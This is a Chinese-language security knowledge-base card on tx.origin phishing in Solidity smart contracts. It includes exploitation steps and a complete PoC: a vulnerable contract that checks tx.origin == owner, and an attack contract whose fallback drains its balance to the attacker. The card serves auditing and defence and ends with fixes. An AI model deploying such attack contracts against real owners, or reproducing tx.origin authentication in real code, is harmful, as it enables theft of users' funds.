---
id: blockchain-solidity-txorigin-owner-phishing-fallback-withdraw
title: tx.origin 钓鱼：目标合约用 require(tx.origin == owner) 鉴权，攻击合约在受害者转账触发的 fallback 中调用 withdrawAll(attacker)，tx.origin 仍是受害者通过校验
type: scenario
domain: blockchain
path: blockchain/solidity
technique: tx-origin-owner-require-phishing-fallback-withdraw
tags:
- blockchain
- solidity
- evm
- tx-origin
- phishing
- access-control
- fallback
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-19'
verification:
  verified_by: V1384
  verified_at: '2026-12-19T12:03:29+08:00'
  notes: 已对照原文全文核对：tx.origin 为最初 EOA 而 msg.sender 为上一层调用者（三合约 A→B→C 实验一致）；Phishable 的 require(tx.origin == owner) + withdrawAll(_recipient) 与 AttackContract fallback 调 withdrawAll(attacker) 的钓鱼链、触发条件与利用步骤均与原文一致。原文为代码示例+文字推演，未提供真机交易截图，PoC 为原文给出的完整合约代码。原文未声明受影响版本区间，affected_versions 缺省正确。另：原文构造函数误命名部分已由既有 verified 卡（misnamed-constructor 与 function constructor keyword 两张）覆盖，非漏抽。
url: /docs/blockchain/solidity/blockchain-solidity-txorigin-owner-phishing-fallback-withdraw/
draft: false
kb_aliases:
- tx.origin 钓鱼
- Phishable
- require(tx.origin == owner) 绕过
- tx.origin 鉴权钓鱼合约
- fallback 调用 withdrawAll
---

## 一句话结论

目标合约用 `require(tx.origin == owner)` 做转账鉴权时，攻击者部署一个在 fallback 中调用 `withdrawAll(attacker)` 的攻击合约，并诱导 owner（受害者 EOA）向该攻击合约发起一笔交易：调用链 `用户 → 攻击合约 fallback → 目标合约` 中 `tx.origin` 仍是受害者地址（= owner），require 通过，目标合约余额被转给攻击者——即 tx.origin 钓鱼。

## 原理

- `tx.origin` 是整笔交易最初发起者（外部账户）的地址，跨多层合约调用保持不变；`msg.sender` 是当前调用栈上一层的直接调用者。`A(EOA) → B(合约) → C(合约)` 时 C 看到 `msg.sender = B`、`tx.origin = A`。
- 目标合约 `Phishable` 的转账函数：`function withdrawAll(address _recipient) public { require(tx.origin == owner); _recipient.transfer(this.balance); }`。鉴权本意是“只有 owner 本人能取款”，但用 `tx.origin` 判定后，任何由 owner 发起的交易链路上的合约调用都能通过。
- 攻击合约 `AttackContract` 的构造函数保存目标合约与攻击者地址，fallback `function () { phishableContract.withdrawAll(attacker); }`：Solidity 合约收到转账时会自动执行 fallback，因此只要受害者给攻击合约转一笔账（哪怕一个小额），fallback 就会带着受害者的 `tx.origin` 回调目标合约。
- `withdrawAll(attacker)` 里的 `_recipient` 完全由调用者指定，攻击者传自己的地址，于是 `_recipient.transfer(this.balance)` 把目标合约全部余额转给攻击者。
- 关键点：受害者不需要与目标合约直接交互；攻击者只需要诱导受害者向攻击合约发起任意交易（诈骗、诱导转账等）。`msg.sender` 的检查（若写成 `require(msg.sender == owner)`）在这条链上会看到攻击合约地址而拒绝，所以 `tx.origin` 鉴权是根因。
- 这也说明 `tx.origin` 是“交易源头”，与“当前调用者是否可信”无关：任何中间合约（恶意合约、被钓鱼的正常 dApp）都会让 `tx.origin` 与 `msg.sender` 不同，用 `tx.origin` 做身份认证天然可被中间合约绕过。

## 触发条件

- 目标合约用 `tx.origin` 参与鉴权（如 `require(tx.origin == owner)`、`require(tx.origin == msg.sender)` 等）。
- 鉴权后的操作有价值（转走余额、改 owner、白名单等）。
- 攻击者能部署攻击合约，并诱导 owner（或目标合约认可的 EOA）向攻击合约发起一笔交易（转账/调用）。
- 目标合约有余额可被 `transfer` 取走。

## 利用步骤

1. 审计目标源码，找到 `require(tx.origin == owner)` 之后的转账/特权函数（本例 `withdrawAll(address _recipient)`）。
2. 部署攻击合约 `AttackContract(Phishable 地址, attacker 地址)`，其 fallback 调用 `phishableContract.withdrawAll(attacker)`。
3. 诱导受害者（owner EOA）向攻击合约发起交易（转账即可触发 fallback）。
4. fallback 内调用 `withdrawAll(attacker)`：`tx.origin = 受害者 = owner`，require 通过。
5. 目标合约把 `this.balance` 通过 `_recipient.transfer` 转给 attacker。

## PoC

原文示例（目标合约 + 攻击合约）：

```solidity
contract Phishable {
    address public owner;

    constructor (address _owner) {
        owner = _owner;
    }

    function () public payable {} // collect ether

    function withdrawAll(address _recipient) public {
        require(tx.origin == owner);
        _recipient.transfer(this.balance);
    }
}

contract AttackContract {
    Phishable phishableContract;
    address attacker; // The attackers address to receive funds.

    constructor (Phishable _phishableContract, address _attackerAddress) {
        phishableContract = _phishableContract;
        attacker = _attackerAddress;
    }

    function () {
        phishableContract.withdrawAll(attacker);
    }
}
```

## 变体与关联

- 直接相关的既有卡：[[blockchain-solidity-txorigin-msgsender-owner-hijack]]（`tx.origin != msg.sender` 判定被反转，经中间合约改 owner；其“变体”一节即提到 `require(tx.origin == owner)` 钓鱼利用）。
- 同 sink 变体：[[blockchain-solidity-gatekeeper-one-txorigin-gasleft-typecheck-bypass]]（`tx.origin == msg.sender` 反女巫检查被中间合约绕过）。
- 变体：把 `withdrawAll` 换成任何 `tx.origin` 保护的敏感函数（改 owner、白名单、投票）；攻击合约也可不用 fallback，而是提供任意被诱导调用的函数。
- 防御对照：应改用 `require(msg.sender == owner)`。

## 检测与防御

- 审计：全局搜索 `tx.origin`，凡进入 `require`/`if` 的鉴权都列为高危；确认能否经中间合约由受害者替你触发。
- 修复：鉴权一律用 `msg.sender`（配合 owner 检查或 AccessControl）；不要用 `tx.origin` 做身份认证。
- 测试：从另一个合约调用所有带 `tx.origin` 检查的函数，断言权限行为与直接 EOA 调用一致。
- 用户侧：不要向陌生合约发起交易/授权。
